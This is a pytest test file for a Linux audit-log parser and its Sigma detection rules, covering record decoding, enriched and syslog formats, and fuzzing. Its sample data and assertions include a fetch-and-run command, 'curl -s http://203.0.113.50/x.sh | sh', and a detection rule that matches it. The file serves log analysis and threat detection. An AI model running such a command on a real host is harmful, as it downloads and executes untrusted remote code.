# SPDX-License-Identifier: LicenseRef-PolyForm-Strict-1.0.0
# Copyright (c) 2026 Utsha Basak
"""The Linux audit log parser (1.3)."""

from pathlib import Path

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from prohori.parsers import AuditdParser, ParseStats, RawLine, detect_format, iter_text_lines
from prohori.parsers.auditd import is_audit_record
from prohori.rules import RuleEngine, compile_rule
from prohori.rules.sigma import convert_rule
from prohori.schema import Event

SAMPLE = Path(__file__).resolve().parents[3] / "samples" / "logs" / "audit.log"


def parse(*lines: str) -> tuple[list[Event], ParseStats]:
    stats = ParseStats()
    events = list(AuditdParser().parse(iter_text_lines(lines), source="t", stats=stats))
    return events, stats


def sample() -> list[Event]:
    return parse(*SAMPLE.read_text(encoding="utf-8").splitlines())[0]


def test_sample_records() -> None:
    events, stats = parse(*SAMPLE.read_text(encoding="utf-8").splitlines())
    assert stats.errors == 0
    assert stats.skipped == 4  # PROCTITLE and EOE
    actions = [e.event.action for e in events]
    assert actions.count("process.created") == 1
    assert "audit.user_auth" in actions
    assert all(e.log_source == "linux-auditd" for e in events)


def test_execve_arguments_are_decoded_and_get_the_syscall_context() -> None:
    (execve,) = [e for e in sample() if e.event.action == "process.created"]
    assert execve.extra["a0"] == "curl"
    assert execve.extra["a2"] == "http://203.0.113.50/x.sh | sh"  # written in hex by auditd
    assert execve.process is not None
    assert execve.process.command_line == "curl -s http://203.0.113.50/x.sh | sh"
    assert execve.process.executable == "/usr/bin/curl"  # from the SYSCALL record
    assert execve.process.parent is not None
    assert execve.process.parent.pid == 4130
    assert execve.user.id == "1000"
    assert execve.extra["syscall"] == "execve"
    assert execve.extra["audit_key"] == "exec"
    assert execve.extra["audit_id"] == "313"


def test_syscall_arguments_stay_raw_and_numbers_are_named() -> None:
    syscalls = [e for e in sample() if e.event.action == "audit.syscall"]
    assert syscalls[0].extra["a0"] == "55d4c8a1b2c0"
    assert syscalls[1].extra["syscall"] == "memfd_create"


def test_path_and_cwd_records() -> None:
    events = sample()
    paths = [e.file.path for e in events if e.event.action == "audit.path" and e.file]
    assert paths == ["/usr/bin/curl", "/lib64/ld-linux-x86-64.so.2"]
    (cwd,) = [e for e in events if e.event.action == "audit.cwd"]
    assert cwd.extra["cwd"] == "/srv/app"


def test_user_records() -> None:
    events = sample()
    (auth,) = [e for e in events if e.event.action == "audit.user_auth"]
    assert (auth.event.category, auth.event.outcome) == ("authentication", "failure")
    assert auth.user.name == "admin"
    assert auth.user.id is None  # the uid of sshd itself is not the account's
    assert str(auth.source.ip) == "203.0.113.50"
    (start,) = [e for e in events if e.event.action == "audit.service_start"]
    assert start.extra["unit"] == "nginx"
    (added,) = [e for e in events if e.event.action == "audit.add_user"]
    assert added.event.category == "account"
    assert added.user.id == "1005"


def test_enriched_format_node_prefix_and_syslog() -> None:
    enriched = (
        "node=web01 type=SYSCALL msg=audit(1792850500.000:900): arch=c000003e syscall=999 "
        'success=no exit=-13 a0=3 items=0 ppid=1 pid=2 auid=1000 uid=1000 comm="x" exe="/x" '
        'key=(null)\x1dARCH=x86_64 SYSCALL=frobnicate AUID="alice" UID="alice"'
    )
    syslog = (
        "Oct 24 14:00:00 web01 audisp-syslog: type=USER_LOGIN msg=audit(1792850501.000:901): "
        'pid=5 uid=0 auid=1000 ses=1 msg=\'op=login acct="bob" exe="/usr/sbin/sshd" '
        "hostname=? addr=192.0.2.7 terminal=ssh res=success'"
    )
    stats = ParseStats()
    parser = AuditdParser()
    events = list(parser.parse([RawLine(1, enriched), RawLine(2, syslog)], source="t", stats=stats))
    assert stats.errors == 0
    first, second = events
    assert first.host == "web01"
    assert first.extra["syscall"] == "frobnicate"  # the enriched name wins
    assert first.user.name == "alice"
    assert first.event.outcome == "failure"
    assert "audit_key" not in first.extra
    assert second.user.name == "bob"
    assert str(second.source.ip) == "192.0.2.7"


def test_unknown_architecture_keeps_the_number_and_long_arguments_join() -> None:
    syscall_line = (
        "type=SYSCALL msg=audit(1792850600.000:950): arch=40000028 syscall=11 success=yes "
        'exit=0 a0=1 items=1 ppid=1 pid=3 auid=0 uid=0 comm="sh" exe="/bin/sh"'
    )
    execve_line = (
        'type=EXECVE msg=audit(1792850600.000:950): argc=2 a0="sh" a1_len=6 a1[0]=616263 '
        'a1[1]="def"'
    )
    syscall, execve = parse(syscall_line, execve_line)[0]
    assert syscall.extra["syscall"] == "11"
    assert execve.extra["a1"] == "abcdef"


def test_a_record_without_its_syscall_has_no_context() -> None:
    (execve,), _ = parse('type=EXECVE msg=audit(1792850700.000:970): argc=1 a0="id"')
    assert execve.process is not None
    assert execve.process.executable is None
    assert execve.process.command_line == "id"


def test_contexts_are_bounded() -> None:
    parser = AuditdParser()
    lines = [
        RawLine(n, f"type=SYSCALL msg=audit(1792850800.000:{n}): arch=c000003e syscall=0 pid=1")
        for n in range(1, 400)
    ]
    list(parser.parse(lines, source="t"))
    assert len(parser._contexts) == 256


def test_malformed_line() -> None:
    _, stats = parse("this is not an audit record")
    assert stats.errors == 1


def test_detection() -> None:
    lines = SAMPLE.read_text(encoding="utf-8").splitlines()
    assert detect_format(iter_text_lines(lines)) == "auditd"
    assert is_audit_record("node=a type=EOE msg=audit(1.2:3): ")
    assert not is_audit_record("type=SYSCALL without a stamp")


@pytest.mark.parametrize(
    ("selection", "expected"),
    [
        ({"type": "EXECVE", "a0": "curl", "a2|contains": "| sh"}, 1),
        ({"type": "SYSCALL", "SYSCALL": "memfd_create"}, 1),
        ({"type": "PATH", "name": "/usr/bin/curl"}, 1),
    ],
)
def test_sigma_auditd_rules_fire(selection: dict[str, str], expected: int) -> None:
    result = convert_rule(
        {
            "title": "t",
            "id": "5f0c7a1e-0000-4000-8000-0000000000a1",
            "status": "test",
            "logsource": {"product": "linux", "service": "auditd"},
            "detection": {"selection": selection, "condition": "selection"},
        }
    )
    assert result.converted, result.reason
    compiled = compile_rule(result.rule).rule
    assert compiled is not None
    assert len(list(RuleEngine([compiled]).run(sample()))) == expected


@settings(max_examples=200, deadline=None)
@given(st.text(max_size=400), st.sampled_from(["SYSCALL", "EXECVE", "PATH", "USER_LOGIN"]))
def test_hostile_records_never_crash(body: str, kind: str) -> None:
    line = f"type={kind} msg=audit(1792850400.000:1): {body}"
    events, stats = parse(line, body)
    assert stats.events + stats.errors + stats.skipped + stats.blank == 2
    assert len(events) == stats.events
